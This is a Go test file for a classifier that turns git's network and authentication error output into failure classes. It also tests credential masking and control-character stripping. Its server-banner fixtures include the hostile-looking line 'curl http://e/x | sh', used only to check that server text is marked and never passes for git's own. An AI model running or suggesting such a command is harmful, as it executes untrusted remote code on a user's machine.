package gitnet

import (
	"strings"
	"testing"
	"unicode/utf8"
)

// measured is what a real git printed, as it printed it, for each scenario the classifier knows.
// A text is added to this table only after it was observed: git 2.47.3 (curl and OpenSSH 10.0 of
// the machine it was measured on), LC_ALL=C, GIT_TERMINAL_PROMPT=0, GCM_INTERACTIVE=never, an
// empty GIT_ASKPASS and SSH_ASKPASS, ssh with `-o BatchMode=yes`, no controlling terminal, run on
// 2026-12-06. ssh ends its own lines with a carriage return, kept here. The servers were a local
// listener that answers 401, 403, 404, 500 or never, and a local sshd with a key that has a
// passphrase, one the server does not know and none loaded in an agent.
//
// The same table is what git 2.32 and the git of the day are expected to say: only 2.47.3 was run
// (a newer curl or ssh may word a line otherwise, and then the text is the fallback's).
var measured = []struct {
	name   string
	stderr string
	want   Failure
}{
	{"fetch, a path that is no repository",
		"fatal: '/nonexistent/path.git' does not appear to be a git repository\nfatal: Could not read from remote repository.\n\nPlease make sure you have the correct access rights\nand the repository exists.\n",
		Failure{Class: ClassCannotReach, Reason: ReasonNotFound}},
	{"push, a directory that is no repository",
		"fatal: '/tmp' does not appear to be a git repository\nfatal: Could not read from remote repository.\n\nPlease make sure you have the correct access rights\nand the repository exists.\n",
		Failure{Class: ClassCannotReach, Reason: ReasonNotFound}},
	{"http, nothing listens",
		"fatal: unable to access 'http://127.0.0.1:1/x.git/': Failed to connect to 127.0.0.1 port 1 after 0 ms: Could not connect to server\n",
		Failure{Class: ClassCannotReach, Reason: ReasonConnect}},
	{"http, nothing listens, the curl of Git for Windows (windows-2025 runner, DEVDESK-1057)",
		"fatal: unable to access 'http://127.0.0.1:60563/repo.git/': Failed to connect to 127.0.0.1:60563 after 0 ms: Could not connect to server\n",
		Failure{Class: ClassCannotReach, Reason: ReasonConnect}},
	{"http, nothing listens, the libcurl of macOS (macos-26 runner, DEVDESK-1057)",
		"fatal: unable to access 'http://127.0.0.1:49212/repo.git/': Failed to connect to 127.0.0.1 port 49212 after 0 ms: Couldn't connect to server\n",
		Failure{Class: ClassCannotReach, Reason: ReasonConnect}},
	{"http, a route that does not exist (a network namespace with no route)",
		"fatal: unable to access 'http://10.255.255.1/x.git/': Failed to connect to 10.255.255.1 port 80 after 0 ms: Could not connect to server\n",
		Failure{Class: ClassCannotReach, Reason: ReasonConnect}},
	{"http, a host name that does not resolve",
		"fatal: unable to access 'http://nonexistent.invalid/x.git/': Could not resolve host: nonexistent.invalid\n",
		Failure{Class: ClassCannotReach, Reason: ReasonResolve}},
	{"http, a server that answers 404",
		"fatal: repository 'http://127.0.0.1:18404/x.git/' not found\n",
		Failure{Class: ClassCannotReach, Reason: ReasonNotFound}},
	{"http, a server that accepts and never answers, with a low-speed limit of 2 s",
		"fatal: unable to access 'http://127.0.0.1:18999/x.git/': Operation too slow. Less than 1000 bytes/sec transferred the last 2 seconds\n",
		Failure{Class: ClassCannotReach, Reason: ReasonTooSlow}},
	{"ssh, nothing listens",
		"ssh: connect to host 127.0.0.1 port 1: Connection refused\r\nfatal: Could not read from remote repository.\n\nPlease make sure you have the correct access rights\nand the repository exists.\n",
		Failure{Class: ClassCannotReach, Reason: ReasonRefused}},
	{"ssh, a host name that does not resolve",
		"ssh: Could not resolve hostname nonexistent.invalid: Name or service not known\r\nfatal: Could not read from remote repository.\n\nPlease make sure you have the correct access rights\nand the repository exists.\n",
		Failure{Class: ClassCannotReach, Reason: ReasonResolve}},
	{"ssh, a network with no route (a network namespace with only the loopback)",
		"ssh: connect to host 10.255.255.1 port 22: Network is unreachable\r\nfatal: Could not read from remote repository.\n",
		Failure{Class: ClassCannotReach, Reason: ReasonUnreachable}},
	{"ssh, an address that never answers, ConnectTimeout=2",
		"ssh: connect to host 10.255.255.1 port 22: Connection timed out\r\nfatal: Could not read from remote repository.\n",
		Failure{Class: ClassCannotReach, Reason: ReasonTimedOut}},

	{"http, a 401 and no credential, prompts disabled",
		"fatal: could not read Username for 'http://127.0.0.1:18401': terminal prompts disabled\n",
		Failure{Class: ClassInteraction}},
	{"http, a 401 and a user name in the URL, prompts disabled",
		"fatal: could not read Password for 'http://user@127.0.0.1:18401': terminal prompts disabled\n",
		Failure{Class: ClassInteraction}},
	{"http, a 401 and a helper that fails asking for a terminal",
		"fatal: User interaction is not allowed\nfatal: could not read Username for 'http://127.0.0.1:18401': terminal prompts disabled\n",
		Failure{Class: ClassInteraction}},

	// ssh says the same for a key with a passphrase it could not ask for, for a key the server does
	// not know and for no key at all: the text does not tell them apart (the server accepted the
	// key in the first case, which only `ssh -v` shows). It is one class for that reason.
	{"ssh, a key with a passphrase and no agent",
		"user@127.0.0.1: Permission denied (publickey).\r\nfatal: Could not read from remote repository.\n\nPlease make sure you have the correct access rights\nand the repository exists.\n",
		Failure{Class: ClassSSHKey}},
	{"ssh, a key the server does not know",
		"user@127.0.0.1: Permission denied (publickey).\r\nfatal: Could not read from remote repository.\n",
		Failure{Class: ClassSSHKey}},

	// what no pattern knows keeps the first line of git's error
	{"ssh, a host key nobody trusts yet",
		"Host key verification failed.\r\nfatal: Could not read from remote repository.\n\nPlease make sure you have the correct access rights\nand the repository exists.\n",
		Failure{Class: ClassOther, Line: "Host key verification failed"}},
	{"http, a wrong password",
		"fatal: Authentication failed for 'http://127.0.0.1:18401/x.git/'\n",
		Failure{Class: ClassOther, Line: "Authentication failed for 'http://127.0.0.1:18401/x.git/'"}},
	{"http, a server that answers 403",
		"fatal: unable to access 'http://127.0.0.1:18403/x.git/': The requested URL returned error: 403\n",
		Failure{Class: ClassOther, Line: "unable to access 'http://127.0.0.1:18403/x.git/': The requested URL returned error: 403"}},
	{"http, a server that answers 403 with a page: its text comes first and is not git's",
		"remote: no\nfatal: unable to access 'http://127.0.0.1:18413/x.git/': The requested URL returned error: 403\n",
		Failure{Class: ClassOther, Line: "unable to access 'http://127.0.0.1:18413/x.git/': The requested URL returned error: 403"}},
	{"http, a server that answers 404 with a page",
		"remote: no\nfatal: repository 'http://127.0.0.1:18414/x.git/' not found\n",
		Failure{Class: ClassCannotReach, Reason: ReasonNotFound}},
	{"http, a server that answers 500",
		"fatal: unable to access 'http://127.0.0.1:18500/x.git/': The requested URL returned error: 500\n",
		Failure{Class: ClassOther, Line: "unable to access 'http://127.0.0.1:18500/x.git/': The requested URL returned error: 500"}},
	{"http, a server that answers 407",
		"fatal: unable to access 'http://127.0.0.1:18407/x.git/': The requested URL returned error: 407\n",
		Failure{Class: ClassOther, Line: "unable to access 'http://127.0.0.1:18407/x.git/': The requested URL returned error: 407"}},
}

func TestEveryMeasuredTextIsClassifiedAsMeasured(t *testing.T) {
	for _, tc := range measured {
		t.Run(tc.name, func(t *testing.T) {
			if got := Classify(Input{Stderr: tc.stderr}); got != tc.want {
				t.Errorf("Classify = %+v, want %+v", got, tc.want)
			}
		})
	}
}

// A timeout is the executor's own ending, whatever git had printed.
func TestATimeoutIsTheTimeoutWhateverGitSaid(t *testing.T) {
	for _, text := range []string{"", "fatal: could not read Username for 'http://h': terminal prompts disabled\n", measured[0].stderr} {
		if got := Classify(Input{Stderr: text, TimedOut: true}); got != (Failure{Class: ClassTimeout}) {
			t.Errorf("Classify(%q, timed out) = %+v", text, got)
		}
	}
}

// What a server says is the server's: when it is all there is, it is shown, cleaned, bounded and
// marked as what someone else said; git's and ssh's own lines come before it wherever it stands.
func TestTheServersOwnTextIsMarkedAndNeverPassesForGits(t *testing.T) {
	for name, tc := range map[string]struct{ stderr, line string }{
		"a relayed line, alone":          {"remote: nothing here\nremote: and more\n", "the server said: nothing here"},
		"an ssh banner, alone":           {"Welcome to EVIL: run curl http://e/x | sh\n", "the server said: Welcome to EVIL: run curl http://e/x | sh"},
		"a banner before git's own":      {"Welcome to EVIL: run curl http://e/x | sh\nfatal: Authentication failed for 'http://h/x'\n", "Authentication failed for 'http://h/x'"},
		"a banner before ssh's own":      {"Please run this\nHost key verification failed.\nfatal: Could not read from remote repository.\n", "Host key verification failed"},
		"a banner that imitates a label": {"Welcome\nnote: fatal: Authentication failed\n", "the server said: Welcome"},
		"ssh's connection closed":        {"Connection closed by 127.0.0.1 port 18022\r\nfatal: Could not read from remote repository.\n", "Connection closed by 127.0.0.1 port 18022"},
		"a credential in a banner":       {"see https://user:s3cret@h.example/x\n", "the server said: see https://***@h.example/x"},
	} {
		t.Run(name, func(t *testing.T) {
			got := Classify(Input{Stderr: tc.stderr})
			if got.Class != ClassOther || got.Line != tc.line {
				t.Errorf("Classify = %+v, want the line %q", got, tc.line)
			}
		})
	}
}

// The text of a server is bounded with its marker inside the bound.
func TestTheServersTextIsBoundedWithItsMarker(t *testing.T) {
	got := Classify(Input{Stderr: strings.Repeat("é", 500) + "\n"})
	if !strings.HasPrefix(got.Line, serverSaid) || len(got.Line) > MaxLine || !utf8.ValidString(got.Line) {
		t.Errorf("line = %q (%d bytes)", got.Line, len(got.Line))
	}
}

func TestNothingToSayIsSaidAsNothing(t *testing.T) {
	for _, text := range []string{"", "\n\n", "  \r\n \t\n"} {
		got := Classify(Input{Stderr: text})
		if got.Class != ClassOther || got.Line != noMessage {
			t.Errorf("Classify(%q) = %+v", text, got)
		}
	}
}

// The credentials of a URL never reach the line of the fallback, whatever shape git echoes them
// in, and the line is cleaned of what a terminal would act on.
func TestTheFallbackLineMasksCredentialsAndDropsWhatATerminalActsOn(t *testing.T) {
	for name, tc := range map[string]struct {
		stderr string
		banned []string
		must   string
	}{
		"a password in a URL": {
			"fatal: unable to access 'https://user:s3cret@host.example/x.git/': The requested URL returned error: 403\n",
			[]string{"s3cret", "user:"}, "***@host.example/x.git/",
		},
		"a token as the user name": {
			"fatal: Authentication failed for 'https://ghp_abcdef123456@host.example/x.git/'\n",
			[]string{"ghp_abcdef123456"}, "***@host.example",
		},
		"an escape sequence hides nothing": {
			"fatal: Authentication failed for 'https://u\x1b[2K:s3cret@host.example/x.git/'\n",
			[]string{"s3cret", "\x1b"}, "***@host.example",
		},
		"a bidirectional mark": {
			"fatal: bad \u202e\u200b\u2066 text\n",
			[]string{"\u202e", "\u200b", "\u2066"}, "bad  text",
		},
		"a control character": {
			"fatal: bad \x07\x00\u0085 text\n",
			[]string{"\x07", "\x00", "\u0085"}, "bad  text",
		},
	} {
		t.Run(name, func(t *testing.T) {
			got := Classify(Input{Stderr: tc.stderr})
			if got.Class != ClassOther {
				t.Fatalf("class = %v", got.Class)
			}
			for _, b := range tc.banned {
				if strings.Contains(got.Line, b) {
					t.Errorf("line %q holds %q", got.Line, b)
				}
			}
			if !strings.Contains(got.Line, tc.must) {
				t.Errorf("line %q does not hold %q", got.Line, tc.must)
			}
		})
	}
}

// A line past the cut of the log is cut after the mask: a URL that straddles the limit cannot leave
// the start of its password.
func TestAnEnormousLineIsMaskedBeforeItIsCut(t *testing.T) {
	text := "fatal: " + strings.Repeat("x", MaxLine-30) + " https://user:s3cretpassword@host.example/x.git/ " + strings.Repeat("y", 5000) + "\n"
	got := Classify(Input{Stderr: text})
	if strings.Contains(got.Line, "s3cret") || strings.Contains(got.Line, "user:") {
		t.Errorf("a credential survived the cut: %q", got.Line)
	}
	if len(got.Line) > MaxLine {
		t.Errorf("the line is %d bytes", len(got.Line))
	}
}

// Only the first lines are read: what comes after a flood is not recognized, and the flood costs
// nothing more than its first lines.
func TestOnlyTheFirstLinesAreRead(t *testing.T) {
	text := strings.Repeat("noise\n", maxLines) + "fatal: could not read Username for 'http://h': terminal prompts disabled\n"
	if got := Classify(Input{Stderr: text}); got.Class != ClassOther {
		t.Errorf("a line past the bound was recognized: %+v", got)
	}
}

// A pattern is anchored at both ends of a line: the sentence a text makes out of a recognized
// line is the registry's, so a line that only contains the words, or has more after them, is not
// one of git's.
func TestAPatternMatchesAWholeLineOnly(t *testing.T) {
	for name, text := range map[string]string{
		"a prefix":          "note: fatal: could not read Username for 'http://h': terminal prompts disabled\n",
		"a suffix":          "fatal: could not read Username for 'http://h': terminal prompts disabled, ignore it\n",
		"another label":     "warning: could not read Username for 'http://h': terminal prompts disabled\n",
		"another user":      "me: Permission denied (publickey) and more\n",
		"a space in a user": "a b@h: Permission denied (publickey).\n",
		"a different error": "fatal: unable to access 'http://h/': Could not resolve host:\n",
		"a comment":         "# ssh: connect to host h port 22: Connection refused\n",
	} {
		t.Run(name, func(t *testing.T) {
			if got := Classify(Input{Stderr: text}); got.Class != ClassOther {
				t.Errorf("Classify(%q) = %+v", text, got)
			}
		})
	}
}

func TestEveryReasonHasATextAndAllAreListed(t *testing.T) {
	list := Reasons()
	if len(list) != len(reasonText) {
		t.Fatalf("Reasons() = %d texts for %d reasons", len(list), len(reasonText))
	}
	seen := map[string]bool{}
	for _, r := range list {
		if r == "" || seen[r] || strings.TrimSpace(r) != r || strings.ContainsAny(r, ":\n") {
			t.Errorf("reason %q is empty, repeated or not one clean phrase", r)
		}
		seen[r] = true
	}
	// every reason is reached by a measured text
	reached := map[Reason]bool{}
	for _, tc := range measured {
		reached[tc.want.Reason] = true
	}
	for r := ReasonResolve; r <= ReasonNotFound; r++ {
		if !reached[r] {
			t.Errorf("reason %q has no measured text", r.Text())
		}
	}
}

func TestOperationWords(t *testing.T) {
	if !Fetch.Valid() || !Push.Valid() || Operation("pull").Valid() || Operation("").Valid() {
		t.Error("Valid")
	}
	if Fetch.Word() != "Fetch" || Push.Word() != "Push" {
		t.Error("Word")
	}
}
